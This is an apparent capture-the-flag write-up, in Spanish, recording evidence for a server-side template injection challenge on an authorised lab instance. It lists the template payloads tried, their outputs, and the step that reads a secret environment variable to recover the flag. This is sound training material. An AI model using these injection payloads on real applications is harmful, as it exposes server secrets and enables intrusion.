# TH-013 — Evidencias

Resumen de las respuestas obtenidas en la instancia autorizada de EduLab.

| Prueba | Respuesta observada | Conclusión |
|---|---|---|
| `{{ 7 * 7 }}` | `49` | La expresión se evalúa en el servidor. |
| `{{ self.__class__ }}` | Error: `self is not defined` | No se confirmó un contexto Jinja/Python. |
| `{{ "hola" \| upper }}` | Error: `upper is not defined` | El filtro no está disponible como en Jinja estándar. |
| `{{ process }}` | `[object process]` | El objeto process de Node.js está accesible. |
| `{{ globalThis }}` | `[object global]` | El objeto global está accesible. |
| `{{ nombre }}` | `ana` | Se resuelve una variable del contexto de plantilla. |
| `{{ Object.keys(process.env) }}` | Lista de nombres de variables, incluida `SECRET_FLAG` | Se identificó el nombre de la variable secreta sin publicar otros valores. |
| Consulta de la variable secreta | `TH{ssti_plantilla_de_certificado_rce}` | Bandera confirmada. |

## Evidencia final

```json
{"rendered":"TH{ssti_plantilla_de_certificado_rce}"}
```

## Higiene de evidencias

- No se incluyen cookies, contraseñas ni tokens de sesión.
- No se publican valores de otras variables de entorno.
- Se conserva únicamente la evidencia necesaria para explicar la resolución.
